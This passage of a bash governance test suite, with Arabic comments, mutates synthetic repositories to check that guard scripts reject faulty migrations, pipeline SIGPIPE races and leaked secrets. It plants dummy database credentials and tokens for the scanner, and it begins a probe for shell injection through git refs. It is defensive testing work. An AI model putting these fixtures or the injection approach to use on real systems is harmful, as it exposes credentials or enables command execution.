_mig_add_nonbase "$M_U7" 0001_x "ALTER TABLE t1 ADD COLUMN c timestamptz DEFAULT now() NOT NULL;"
_mig_add_proof "$M_U7" all-non-baseline
t "النمطُ نفسُهُ معَ DEFAULT يمرُّ — الحارسُ يقيسُ الخطرَ لا الكلمةَ" pass _mig "$M_U7"

M_U8="$(_mig_root u8)"
_mig_add_nonbase "$M_U8" 0001_x "-- ALTER TABLE t1 ADD COLUMN c timestamptz NOT NULL;
$SAFE_ADD"
_mig_add_proof "$M_U8" all-non-baseline
t "النمطُ داخلَ تعليقٍ لا يُسقِط — شرحُ العطبِ ليسَ ارتكابَه" pass _mig "$M_U8"

M_U9="$(_mig_root u9)"
t "لقطةٌ بأساسٍ وحدَه لا يُفعَّلُ عليها البابُ الرابعُ (تدرُّجٌ لا تعجيزٌ)" pass _mig "$M_U9"

# ── البابُ 4-ج: البرهانُ يُقاسُ بتشغيلِهِ لا بعلامةٍ في تعليقٍ (M0-34) ────────
# **والعطبُ كانَ في هذهِ الحزمةِ نفسِها لا في المستودعِ:** كانَ `_mig_add_proof`
# يكتبُ ملفَّ **تعليقٍ محضاً** وتمرُّ حالاتُ القبولِ خضراءَ — أي أنَّ الحارسَ
# كانَ يقبلُ سطرَ تعليقٍ برهاناً، وكانت الحزمةُ **تُصادِقُ على ذلكَ**. فكلُّ
# حالةٍ أدناهُ تنزعُ شرطاً واحداً من الخمسِ وتطلبُ الرفضَ.

M_P1="$(_mig_root p_notest)"; _mig_add_nonbase "$M_P1" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P1" all-non-baseline upgrade-proof.md
t "علامةُ برهانٍ في ملفٍّ لا يُنفِّذُهُ المُشغِّلُ (ليسَ .test.ts) تُسقِط" fail _mig "$M_P1"

M_P2="$(_mig_root p_nocase)"; _mig_add_nonbase "$M_P2" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P2" all-non-baseline
_mig_proof_strip "$M_P2" '^  it\('
t "برهانٌ بلا دعوى تشغيلٍ («it(») تُسقِط — تعليقٌ يشرحُ برهاناً ليسَ برهاناً" fail _mig "$M_P2"

M_P3="$(_mig_root p_skip)"; _mig_add_nonbase "$M_P3" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P3" all-non-baseline
sed -i 's|describe.skipIf(!process.env.DATABASE_URL)|describe.skip|' \
  "$M_P3/services/svc-a/src/__tests__/upgrade.integration.test.ts"
t "برهانٌ مُتخطًّى بلا شرطٍ (describe.skip) تُسقِط" fail _mig "$M_P3"

M_P3B="$(_mig_root p_skipif)"; _mig_add_nonbase "$M_P3B" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P3B" all-non-baseline
t "تخطٍّ بشرطِ بيئةٍ مقيسٍ (skipIf) يمرُّ — الحارسُ يفرِّقُ الشرطَ من الأبديِّ" pass _mig "$M_P3B"

M_P4="$(_mig_root p_noseed)"; _mig_add_nonbase "$M_P4" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P4" all-non-baseline
_mig_proof_strip "$M_P4" 'INSERT INTO'
t "برهانٌ لا يزرعُ صفّاً («INSERT INTO» غائبٌ) تُسقِط — الفراغُ يُخفي 23502" fail _mig "$M_P4"

M_P5="$(_mig_root p_nojournal)"; _mig_add_nonbase "$M_P5" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P5" all-non-baseline
_mig_proof_strip "$M_P5" '_journal\.json'
t "برهانٌ لا يقرأُ الـjournal تُسقِط — برهانٌ على SQL في الاختبارِ لا على الترحيلِ" fail _mig "$M_P5"

M_P6="$(_mig_root p_todo)"; _mig_add_nonbase "$M_P6" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_P6" all-non-baseline
sed -i 's|  it(|  it.todo(|' "$M_P6/services/svc-a/src/__tests__/upgrade.integration.test.ts"
t "دعوى «it.todo» تُسقِط — وعدُ برهانٍ ليسَ برهاناً" fail _mig "$M_P6"

# والمستودعُ الحقيقيُّ هوَ الحالةُ الأصدقُ: برهانُ التوصيلِ القائمُ يستوفي الخمسَ.
t "برهانُ التوصيلِ في المستودعِ الحقيقيِّ يستوفي شروطَ البابِ 4-ج" pass bash "$MIG_SRC"

# ── البابُ 5: خدمةٌ لها قاعدةٌ فعليّةٌ وليست منتظِمةً (M0-23 · موجةُ البحثِ) ──
# والعطبُ المقيسُ الذي دعا إليهِ: خدمةُ البحثِ كانت تمرُّ بالإعلانِ وحدَهُ معَ عقدٍ
# حقيقيٍّ وطبقةِ pg تعملُ، مخفيّةً بينَ ثلاثةَ عشرَ هيكلاً فارغاً. وحالةُ `svc-b`
# في الجذرِ الأساسِ هيَ الوجهُ الموجبُ: مرآةٌ بلا عقدٍ ولا pg — وتبقى تمرُّ في
# الحالاتِ كلِّها أعلاهُ، فالبابُ لا يعاقبُ التدرُّجَ.
_mig_real_db() { # _mig_real_db <root> — يجعلُ svc-b خدمةً ذاتَ قاعدةٍ فعليّةٍ غيرَ منتظِمةٍ
  mkdir -p "$1/services/svc-b/contracts"
  printf 'CREATE TABLE IF NOT EXISTS svc_b_rows (id uuid PRIMARY KEY);\n' \
    > "$1/services/svc-b/contracts/schema.sql"
  printf 'import { Pool } from "pg";\nexport const pool = new Pool();\n' \
    > "$1/services/svc-b/src/db/pool.ts"
}

M_E1="$(_mig_root e1)"; _mig_real_db "$M_E1"
t "خدمةٌ بعقدٍ فيهِ CREATE TABLE واستيرادِ pg ولا journal تُسقِط" fail _mig "$M_E1"

# والعلامتانِ معاً شرطٌ لا إحداهما: عقدٌ بلا طبقةٍ نموذجٌ مكتوبٌ، وطبقةٌ بلا عقدٍ
# خدمةٌ تقرأُ من قاعدةِ غيرِها — وكلتاهما حالةٌ قائمةٌ في المستودعِ فعلاً.
M_E2="$(_mig_root e2)"; mkdir -p "$M_E2/services/svc-b/contracts"
printf 'CREATE TABLE IF NOT EXISTS svc_b_rows (id uuid PRIMARY KEY);\n' > "$M_E2/services/svc-b/contracts/schema.sql"
t "عقدٌ بلا استيرادِ pg لا يُسقِط — نموذجٌ مكتوبٌ لا قاعدةٌ تعملُ" pass _mig "$M_E2"

M_E3="$(_mig_root e3)"
printf 'import { Pool } from "pg";\nexport const pool = new Pool();\n' > "$M_E3/services/svc-b/src/db/pool.ts"
t "استيرادُ pg بلا عقدٍ لا يُسقِط — قارئٌ من قاعدةِ غيرِها" pass _mig "$M_E3"

M_E4="$(_mig_root e4)"; _mig_real_db "$M_E4"
printf -- '-- @wasla-migrations-exempt: قاعدةٌ مملوكةٌ لطرفٍ ثالثٍ لا يملكُ المستودعُ ترقيتَها\n%s' \
  "$(cat "$M_E4/services/svc-b/contracts/schema.sql")" > "$M_E4/services/svc-b/contracts/schema.sql"
t "إعفاءٌ مُعلَنٌ بسببٍ مكتوبٍ يُمرِّرُ ويُعلَن" pass _mig "$M_E4"

M_E5="$(_mig_root e5)"; _mig_real_db "$M_E5"
printf -- '-- @wasla-migrations-exempt: لاحقاً\n%s' \
  "$(cat "$M_E5/services/svc-b/contracts/schema.sql")" > "$M_E5/services/svc-b/contracts/schema.sql"
t "إعفاءٌ بسببٍ مقتضبٍ يُسقِطُ — العلامةُ لا تُسكِتُ باباً بكلمةٍ" fail _mig "$M_E5"

M_E6="$(_mig_root e6)"; _mig_real_db "$M_E6"
mkdir -p "$M_E6/services/svc-b/drizzle/meta"
printf '{"version":"7","dialect":"postgresql","entries":[{"idx":0,"version":"7","when":1,"tag":"0000_b"}]}\n' \
  > "$M_E6/services/svc-b/drizzle/meta/_journal.json"
printf 'CREATE TABLE svc_b_rows (id uuid PRIMARY KEY);\n' > "$M_E6/services/svc-b/drizzle/0000_b.sql"
printf 'DROP TABLE IF EXISTS svc_b_rows;\n' > "$M_E6/services/svc-b/drizzle/0000_b.down.sql"
t "والانتظامُ هوَ المخرجُ: الخدمةُ نفسُها بـjournal ورفيقِ ترجعٍ تمرُّ" pass _mig "$M_E6"

printf '\n\033[1m[ن] حتميّةُ الحرّاسِ — لا سباقَ إشارةٍ يُقرَأُ حكماً (RISK-0037)\033[0m\n'
# **العطبُ المقيسُ:** `printf '%s\n' "${ARR[@]}" | grep -qxF "$x"` تحتَ `pipefail`
# يرفضُ عضويّةً **موجودةً** حينَ يخرجُ `grep` عندَ أوّلِ تطابقٍ فيموتُ `printf`
# بـ`SIGPIPE` فتصيرُ حالةُ الأنبوبِ 141. مقيساً بـ300 إعادةٍ: 9 رفضاتٍ كاذبةٍ
# للمقارنةِ الواحدةِ · 0 من 300 بلا أنبوبٍ. وقد أسقطَ دفعةَ M1-04 مرّتَينِ على
# شفرةٍ ووثائقَ لم يتغيَّرْ فيهما حرفٌ.
#
# **ولمَ لا يُبرهَنُ العطبُ باحتمالٍ هنا:** حالةٌ تنجحُ 99.8% من المرّاتِ هي عينُ
# ما نُعالجُه. فيُبرهَنُ **حتميّاً**: مُنتِجٌ يكتبُ ميغابايتاتٍ (200 ألفِ سطرٍ)
# و`grep` يخرجُ عندَ السطرِ الأوّلِ — فالكتابةُ في أنبوبٍ مُغلَقٍ مؤكَّدةٌ لا
# مُحتملةٌ، والحالةُ تُسقِطُ في كلِّ تشغيلٍ أو لا تُسقِطُ أبداً.
GP="$REPO_ROOT/scripts/checks/validate-guard-pipelines.sh"

# **لمَ يُركَّبُ الأنبوبُ حرفاً في كلِّ لقمةٍ أدناهُ:** حارسُ الأنابيبِ يفحصُ
# `scripts/**/*.sh` **كلَّها وهذا الملفُّ منها** — ولا يُستثنى ملفٌّ بالاسمِ، فإنّ
# استثناءَ ملفٍّ يفتحُ باباً لاستثناءِ غيرِه. فتُبنى اللقماتُ المعيبةُ بتركيبِ
# الحرفِ، فتبقى **معيبةً وقتَ التشغيلِ** — وهو موضعُ البرهانِ — بلا أن تُدخِلَ
# النمطَ إلى نصٍّ يُشغَّلُ في المستودعِ.
PIPE_CH='|'

t "حارسُ الأنابيبِ يمرُّ على نصوصِ المستودعِ كلِّها" pass bash "$GP" "$REPO_ROOT"

# طفرةٌ: النمطُ يعودُ في نصٍّ جديدٍ — وهو بعينِه ما وقعَ ثلاثَ مرّاتٍ
GP_BAD=/tmp/gov_gp_bad; rm -rf "$GP_BAD"; mkdir -p "$GP_BAD/scripts/checks"
printf '#!/usr/bin/env bash\nset -uo pipefail\nA=(x y)\nprintf "%%s\\n" "${A[@]}" %s grep -qxF "$1" || echo no\n' \
  "$PIPE_CH" > "$GP_BAD/scripts/checks/bad.sh"
t "عودةُ النمطِ في نصِّ حارسٍ جديدٍ تُسقِط" fail bash "$GP" "$GP_BAD"

# وصيغةُ `-Fxq` (ترتيبٌ آخرُ للأعلامِ) لا تُفلِتُ: الحارسُ يفحصُ المعنى لا الحرف
GP_BAD2=/tmp/gov_gp_bad2; rm -rf "$GP_BAD2"; mkdir -p "$GP_BAD2/scripts/checks"
printf '#!/usr/bin/env bash\nset -uo pipefail\ncat /etc/hostname %s grep -Fxq "x"\n' \
  "$PIPE_CH" > "$GP_BAD2/scripts/checks/bad2.sh"
t "ترتيبٌ آخرُ للأعلامِ (-Fxq) لا يُفلِتُ من الحارسِ" fail bash "$GP" "$GP_BAD2"

# والتعليلُ المكتوبُ لعطبٍ مُعالَجٍ يذكرُ النمطَ نصّاً — ومنعُ ذكرِه يمحو الدليلَ
GP_CMT=/tmp/gov_gp_cmt; rm -rf "$GP_CMT"; mkdir -p "$GP_CMT/scripts/checks"
printf '#!/usr/bin/env bash\nset -uo pipefail\n# عُولِجَ: كانَ printf ... %s grep -qxF ... فيرفضُ الصحيحَ (RISK-0037)\ntrue\n' \
  "$PIPE_CH" > "$GP_CMT/scripts/checks/ok.sh"
t "ذكرُ النمطِ في تعليلٍ مكتوبٍ يمرُّ (لا يُمحى دليلٌ سابقٌ)" pass bash "$GP" "$GP_CMT"

# ── برهانُ العطبِ والرقعةِ حتميّاً، لا احتماليّاً ───────────────────────────
GP_P=/tmp/gov_gp_proof; rm -rf "$GP_P"; mkdir -p "$GP_P"
printf 'set -uo pipefail\nmapfile -t A < <(seq 1 200000)\nprintf "%%s\\n" "${A[@]}" %s grep -qxF "1"\n' \
  "$PIPE_CH" > "$GP_P/old-array.sh"
cat > "$GP_P/new-array.sh" <<'SH'
set -uo pipefail
mapfile -t A < <(seq 1 200000)
has_exact() { local n="$1"; shift; local i; for i in "$@"; do [[ "$i" == "$n" ]] && return 0; done; return 1; }
has_exact "1" "${A[@]}"
SH
printf 'set -uo pipefail\nBIG="$(seq 1 200000)"\nprintf "%%s" "$BIG" %s grep -q "^1$"\n' \
  "$PIPE_CH" > "$GP_P/old-text.sh"
cat > "$GP_P/new-text.sh" <<'SH'
set -uo pipefail
BIG="$(seq 1 200000)"
grep -q '^1$' <<< "$BIG"
SH
t "النمطُ القديمُ يرفضُ عضويّةً موجودةً (سباقُ SIGPIPE حتميّاً)" fail bash "$GP_P/old-array.sh"
t "مقارنةُ الغلافِ (has_exact) تُثبِتُ العضويّةَ نفسَها" pass bash "$GP_P/new-array.sh"
t "أنبوبُ نصٍّ إلى grep -q يرفضُ مُطابِقاً موجوداً" fail bash "$GP_P/old-text.sh"
t "السلسلةُ الواردةُ (<<<) تُثبِتُ المُطابِقَ نفسَه" pass bash "$GP_P/new-text.sh"

# ── وثباتُ الحرّاسِ الثلاثةِ المُعالَجةِ: 40 تشغيلاً بلا تقلّب ──────────────
# لا يُقاسُ الإصلاحُ بمرورِ حالةٍ واحدةٍ: العطبُ احتماليٌّ فالحالةُ الواحدةُ تمرُّ
# بالعطبِ أيضاً في 97% من المرّاتِ. والعددُ 40 مُختارٌ لأنّ احتمالَ بقاءِ العطبِ
# مُختفياً فيهِ ≈ 0.03% لكلِّ مقارنةٍ.
sac_stable=1
for _ in $(seq 1 40); do _sac "$S_OK" >/dev/null 2>&1 || sac_stable=0; done
t "حارسُ التغطيةِ يقبلُ سجلّاً صادقاً في 40 تشغيلاً بلا تقلّب" pass test "$sac_stable" = "1"

mig_stable=1
for _ in $(seq 1 40); do _mig "$M_OK" >/dev/null 2>&1 || mig_stable=0; done
t "حارسُ الترحيلاتِ يقبلُ جذراً صحيحاً في 40 تشغيلاً بلا تقلّب" pass test "$mig_stable" = "1"

# ── [س] حارسُ استدعاءِ الاختباراتِ (M0-35) ─────────────────────────────────
# حالاتُهُ في ملفٍّ مستقلٍّ لأنَّها تحملُ **صيغةَ الاستدعاءِ عيّنةً بقصدٍ**،
# والحارسُ يرفضُ تلكَ الصيغةَ. واستثناءُ هذا الملفِّ الضخمِ كلِّهِ كانَ سيفتحُ
# بابَ التفافٍ واسعاً؛ والملفُّ الصغيرُ المُستثنى بابٌ ضيّقٌ مقروءٌ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-test-invocation.sh"

# ── [ش] حارسُ تدقيقِ أحكامِ CI (M0-40) ────────────────────────────────────
# وحالاتُهُ في ملفٍّ مستقلٍّ كذلكَ: تحملُ علاماتَ دعوى الجهلِ عيّنةً بقصدٍ، وهيَ
# نفسُها ما يبحثُ عنهُ الحارسُ في اللوحةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-ci-verdict-audit.sh"

# ── [ص] حارسُ مصفوفةِ سياساتِ التفويضِ (M1-05) ────────────────────────────
# وحالاتُهُ في ملفٍّ مستقلٍّ كذلكَ: كلُّ حالةٍ فيها **تُشوِّهُ مصفوفةً أو وثيقةً**
# ثمَّ تستعيدُها، فخلطُها بحالاتِ السجلِّ يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ
# سائرَ الحزمةِ بلا أن يُسمّى.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-authz-policy.sh"

# ── [ض] حارسُ تركيبِ المنافذِ في الجذرِ (M0-41) ────────────────────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: كلُّ حالةٍ فيها **تفكُّ تركيباً إنتاجيّاً** ثمَّ
# تستعيدُهُ، وخلطُها بغيرِها يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ سائرَ الحزمةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-app-port-wiring.sh"

# ── [ض] حارسُ مخطَّطِ الإعدادِ (M2-04) ──────────────────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: منها ما يُعيدُ توليدَ أرتفاكتٍ مُشتَقٍّ بمُولِّدٍ
# مَطفورٍ، فخلطُها بغيرِها يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ سائرَ الحزمةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-config-schema.sh"

# ── [ط] حارسُ صورةِ الحاويةِ وسلسلةِ توريدِها (M2-01) ──────────────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: كلُّ حالةٍ فيها **تُشوِّهُ أرتفاكتَ بناءٍ أو لقطةَ
# حمايةٍ أو تثبيتَ أداةٍ** ثمَّ تستعيدُهُ، فخلطُها بغيرِها يجعلُ فشلَ استعادةٍ
# واحدةٍ يُلوِّثُ سائرَ الحزمةِ بلا أن يُسمّى.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-container-image.sh"

# ── [ظ] البابُ 10: إقفالُ جردِ حدودِ الدخولِ (M1-04 الموجةُ الثامنة · CLM-0196) ───
# وحالاتُهُ مستقلّةٌ كذلكَ: كلُّها تعملُ في جذرٍ صناعيٍّ في `/tmp` (لا في
# المستودعِ)، وتبني فيهِ **حدَّ دخولٍ لا يفرضُ هويّةً** عيّنةً بقصدٍ — وهوَ عينُ
# ما يرفضُهُ البابُ، فخلطُها بحالاتِ السجلِّ يُشوِّشُ قراءةَ سببِ الإخفاقِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-ingress-boundary.sh"

# ── [غ] حارسُ مخزنِ آثارِ رموزِ الخدمةِ (M1-03 · RISK-0015) ────────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: كلُّ حالةٍ فيها **تُعيدُ العطبَ نفسَهُ عيّنةً بقصدٍ**
# — جذرٌ يختارُ مخزنَ ذاكرةٍ، أو افتراضٌ مقلوبٌ في المِغلافِ — ثمَّ تستعيدُ
# الأصلَ، فخلطُها بغيرِها يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ سائرَ الحزمةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-replay-store.sh"

# ── [م] حارسُ الدمجِ على الرأسِ المعتمَد (CLM-0559 · RISK-0064) ──────────────
. "$REPO_ROOT/scripts/checks/lib/gov-cases-merge-guard.sh"

# ── [ف] حارسُ ربطِ الطلبِ بسلسلةِ الاستعلامِ (M1-03 · RISK-0026) ────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: أربعٌ منها تُشوِّهُ `token.ts` أو حدَّ `fastify` ثمَّ
# تستعيدُهُ، والخامسةُ **تزرعُ** مساعدَ توقيعٍ يقطعُ الاستعلامَ ثمَّ تحذفُهُ —
# فخلطُها بغيرِها يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ سائرَ الحزمةِ بلا أن يُسمّى.
# وفيها **نقيضٌ** مقصودٌ: القطعُ في مقارنةِ مسارٍ يجبُ أن يمرَّ، وإلّا كانَ
# الحارسُ يُدينُ المشروعَ فيُشترى صمتُهُ بتعطيلِهِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-request-binding.sh"

# ── [ق] حارسُ استيرادِ الإنتاجِ من devDependencies (M0-43) ───────────────────
# وحالاتُهُ مستقلّةٌ كذلكَ: كلُّ حالةٍ فيها **تُضيفُ استيرادًا مسمومًا** أو تُحذفُ
# قارئَ الحزمِ ثمَّ تستعيدُهُ، فخلطُها بغيرِها يجعلُ فشلَ استعادةٍ واحدةٍ يُلوِّثُ
# سائرَ الحزمةِ. وفيها **نقيضٌ** مقصودٌ: ``import type`` من ``peerDependencies``
# وحزمةُ ``*-e2e`` تستوردُ من ``devDependencies`` — وكلاهما يجبُ أن يمرَّ، وإلّا
# كانَ الحارسُ يُدينُ المشروعَ فيُشترى صمتُهُ بتعطيلِهِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-prod-deps-guard.sh"

# ── 23) نضارةُ الفروعِ على المنصّةِ (M0-44) ───────────────────────────────────
# حالاتُ هذا الفحصِ تستعملُ ``WASLA_BRANCHES_FILE`` لحقنِ فروعٍ وهميّةٍ بدلاً من
# قراءةِ المنصّةِ — فالحارسَ في ``/tmp`` لا يصلُ إلى GitHub API. والفروعُ
# الوهميّةُ تُثبِتُ أنَّ الحارسَ يصنِّفُ: مُعلَنٌ كدليلٍ يمرُّ، وبائتٌ يُسقِطُ،
# وحذفُ السجلِّ يُسقِطُ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-branch-freshness.sh"

# ── 23-ب) هويّةُ الطلبِ المصطفِّ على merge_group (CLM-0781 · Merge Queue) ─────────────
# السكربتُ الذي يسمّي الفرعَ المحلّيَّ باسمِ الطلبِ المصطفِّ يرفضُ كلَّ تناقض: لكلِّ بابٍ طفرة.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-merge-queue.sh"

# ── 23-ج) السحبُ بـSHA الحدثِ لا باسمِ فرعٍ متحرّك (CLM-0854 · R3-S1 · CodeQL) ─────────
# الحارسُ الساكنُ يرفضُ `ref:` باسمِ فرع، والسكربتُ الذي يسمّي الفرعَ يرفضُ كلَّ تناقض.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-checkout-identity.sh"

# ── 24) عقدُ المسارِ بين التطبيقِ والخدمةِ (M3-08) ─────────────────────────────
# حالاتُهُ مستقلّةٌ: كلُّ حالةٍ **تُضيفُ نداءً أو تُعيدُ تسميةَ مسارِ خدمةٍ أو
# تُشوِّهُ سجلَّ الفجواتِ** ثمَّ تستعيدُهُ، وتُطابِقُ البابَ الذي أسقطَ لا رمزَ الخروجِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-app-api-routes.sh"

# ── 25) أسماءُ دليلِ التدويرِ تطابقُ الشفرة (M3-07) ─────────────────────────────
# طفرتانِ تُعادانِ بعدَ كلٍّ منهما: اسمٌ قديمٌ في الدليلِ يُسقِط، وحذفُ الاسمِ من الشفرةِ يُسقِط.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-runbook-reason-codes.sh"

# ── 28) قوائمُ سماحِ حدِّ القناةِ (ADR-069 §2.8 · CLM-0521) ─────────────────────
# طفراتُ الأبوابِ الخمسةِ (أ–هـ): فتحُ إنتاجٍ لفئةٍ محجوبةٍ، فئةٌ تخالفُ الشفرةَ،
# دليلٌ غائبٌ، مسارٌ لا يناديه التطبيقُ (الفحصُ 24)، ومدخلٌ خارجَ اللقطةِ التاريخيةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-edge-allowlist.sh"

# ── 29) ترطيبُ حدِّ القناةِ في المدخلِ (D6 · CLM-0691) ─────────────────────
# طفراتُ الأبوابِ: مدخلٌ بلا حدٍّ (عيبُ السلفِ)، مسارُ قائمةٍ يحلُّ إلى غائبٍ،
# قائمةٌ ليست JSON، ووحدةُ حدٍّ مفقودةٌ — معَ ضابطٍ موجبٍ للشجرةِ النظيفةِ.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-edge-wiring.sh"

# ── 26/27) STATE-SYNC و«الدمجُ يُغلِقُ الدورة» (M0-52 · ADR-061) ─────────────────
# كلُّ حالةٍ تبني مستودعَ git صناعيّاً في mktemp وتنسخُ إليهِ الحارسَ والخريطةَ الحقيقيَّين،
# وتُطابِقُ سببَ المنعِ لا رمزَ الخروجِ وحدَه. حالاتُ المالكِ A–F وما بعدَها.
. "$REPO_ROOT/scripts/checks/lib/gov-cases-state-sync.sh"

printf '\n\033[1m[ز] حارسُ هيكلِ Terraform (M2-02B)\033[0m\n'
# حارسُ validate-terraform-scaffold.sh يفحصُ البنيةَ ويمنعُ الأسرارَ.
# حالاتُ الطفرةِ تُثبِتُ أنّه يرفضُ سرًّا في ملفِّ .tf — وهو عيبُ أسبقيةِ find
# الذي كانَ يمنعُ الفحصَ من قراءةِ ملفّاتِ .tf إطلاقاً.
# ملاحظةٌ على العملية: CLM-0217 وُسِّعَ نطاقُه بعدَ الكتابةِ لتشملَ scripts/
# وdocs/00-rules/ — ولو أُضيفت هذه المسارات قبلَ الالتزامِ الأولى لما
# فشلَ CI. لا يُمحى هذا بل يُسجَّل: النطاقُ يُحدَّد قبلَ الكتابةِ لا بعدها.
TF_DIR_T="$T/infra/terraform"

# حالةٌ موجبةٌ: الحارسُ ناجحٌ على المستودعِ المنسوخِ.
t "terraform-scaffold ناجحٌ على المستودعِ" pass bash scripts/checks/validate-terraform-scaffold.sh

# طفرةٌ: سرُّ postgresql:// في ملفِّ .tf — يجبُ أن يُرفَض.
printf 'variable "x" { default = "postgresql://postgres:secret@db.example.com:5432/postgres" }' > "$TF_DIR_T/test_mutation.tf"
t "terraform-scaffold يرفضُ سرَّ postgresql:// في .tf" fail bash scripts/checks/validate-terraform-scaffold.sh
rm -f "$TF_DIR_T/test_mutation.tf"

# طفرةٌ: رمزُ Supabase service-role في ملفِّ .tf — يجبُ أن يُرفَض.
# استخدامُ حروفٍ غيرِ سداسيّةٍ عشريةٍ (z) لتفادي حمايةِ الدفعِ في GitHub.
printf 'variable "k" { default = "sbp_zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz" }' > "$TF_DIR_T/test_mutation.tf"
t "terraform-scaffold يرفضُ رمزَ Supabase في .tf" fail bash scripts/checks/validate-terraform-scaffold.sh
rm -f "$TF_DIR_T/test_mutation.tf"

# طفرةٌ: ملفُّ .tfvars حقيقيٌّ — يجبُ أن يُرفَض.
printf 'environment = "test"' > "$TF_DIR_T/test_mutation.tfvars"
t "terraform-scaffold يرفضُ ملفَّ .tfvars" fail bash scripts/checks/validate-terraform-scaffold.sh
rm -f "$TF_DIR_T/test_mutation.tfvars"

printf '\n\033[1m[ح] حارسُ كتالوجِ البيئاتِ (M2-02C)\033[0m\n'
# حارسُ validate-environments.sh يفحصُ خمسَ بيئاتٍ ويمنعُ in-memory fallback
# في staging/production.
ENV_DIR_T="$T/infra/environments"

# حالةٌ موجبةٌ: الحارسُ ناجحٌ على المستودعِ المنسوخِ.
t "environments ناجحٌ على المستودعِ" pass bash scripts/checks/validate-environments.sh

# طفرةٌ: حذفُ بيئةِ production — يجبُ أن يُرفَض.
rm -rf "$ENV_DIR_T/production"
t "environments يرفضُ غيابَ production" fail bash scripts/checks/validate-environments.sh
mkdir -p "$ENV_DIR_T/production"
cp "$REPO_ROOT/infra/environments/production/environment.json" "$ENV_DIR_T/production/environment.json"

# طفرةٌ: production يسمحُ بـ in-memory fallback — يجبُ أن يُرفَض.
python3 -c "
import json
p = '$ENV_DIR_T/production/environment.json'
d = json.load(open(p))
d['allow_in_memory_fallback'] = True
json.dump(d, open(p, 'w'))
"
t "environments يرفضُ in-memory fallback في production" fail bash scripts/checks/validate-environments.sh
# استعادةٌ
cp "$REPO_ROOT/infra/environments/production/environment.json" "$ENV_DIR_T/production/environment.json"

# طفرةٌ: ملفُّ .env حقيقيٌّ — يجبُ أن يُرفَض.
echo 'DATABASE_URL=postgresql://secret@db' > "$ENV_DIR_T/production/.env"
t "environments يرفضُ ملفَّ .env" fail bash scripts/checks/validate-environments.sh
rm -f "$ENV_DIR_T/production/.env"

# طفرةٌ: required_secret غيرُ موجودٍ في السجلِّ — يجبُ أن يُرفَض.
python3 -c "
import json
p = '$ENV_DIR_T/production/environment.json'
d = json.load(open(p))
d['required_secrets'].append('NONEXISTENT_SECRET')
json.dump(d, open(p, 'w'))
"
t "environments يرفضُ متغيّراً غيرَ موجودٍ في السجلِّ" fail bash scripts/checks/validate-environments.sh
cp "$REPO_ROOT/infra/environments/production/environment.json" "$ENV_DIR_T/production/environment.json"

printf '\n\033[1m[هـ-M6-19B] حارسُ سياسةِ تدويرِ الأسرارِ — يرفضُ فعلاً\033[0m\n'
# CLM-0391: النسخةُ الأولى ابتلعت أخطاءَ المُفسِّرِ بـ2>/dev/null فمرَّ مدخلٌ بلا اسمٍ PASS.
INV_T="infra/secrets/secret-inventory.json"
_inv_restore() { cp "$REPO_ROOT/$INV_T" "$INV_T"; }
_inv_mut() { python3 -c "
import json,sys
p='$INV_T'; d=json.load(open(p)); s=d['secrets']
m=sys.argv[1]
if m=='noname': del s[0]['name']
elif m=='freq': s[0]['rotation_frequency']='never'
elif m=='blocked': b=[x for x in s if x['status'].startswith('BLOCKED')][0]; b['notes']=''
elif m=='consumers': s[0]['consumers']=[]
elif m=='dup': s[1]['name']=s[0]['name']
elif m=='status': s[0]['status']='maybe'
json.dump(d,open(p,'w'))
" "$1"; }
_inv_restore
t "تدويرُ الأسرارِ يمرُّ على السجلِّ الحقيقيِّ" pass bash scripts/checks/validate-secret-rotation.sh
for m in noname freq blocked consumers dup status; do
  _inv_mut "$m"
  t "تدويرُ الأسرارِ يرفضُ طفرةَ «$m»" fail bash scripts/checks/validate-secret-rotation.sh
  _inv_restore
done
printf '{ not json' > "$INV_T"
t "تدويرُ الأسرارِ يرفضُ سجلّاً غيرَ JSON" fail bash scripts/checks/validate-secret-rotation.sh
_inv_restore

printf '\n\033[1m[و0] حارسُ الخارطةِ لا يمرّرُ مراجعَه إلى صدفة (CodeQL #80 · CLM-0923)\033[0m\n'
# المرجعان يأتيان من argv أو من BASE_SHA/HEAD_SHA، فلو مرّا بصدفةٍ لنُفِّذَ ما بعدَ `;`.
# على main (execSync بسلسلةٍ) تُنشأ العلامةُ فتفشلُ الحالةُ الأولى؛ وبعدَ الإصلاحِ لا تُنشأ.
_roadmap_probe() { # _roadmap_probe <inject|code-only|code+roadmap>
  local d; d="$(mktemp -d)"
  (
    cd "$d" || exit 90
    git init -q -b main . && git -c user.email=t@t -c user.name=t commit -q --allow-empty -m base
    mkdir -p services/x && echo 1 > services/x/a.ts
    [[ "$1" == "code+roadmap" ]] && echo r > ROADMAP.md
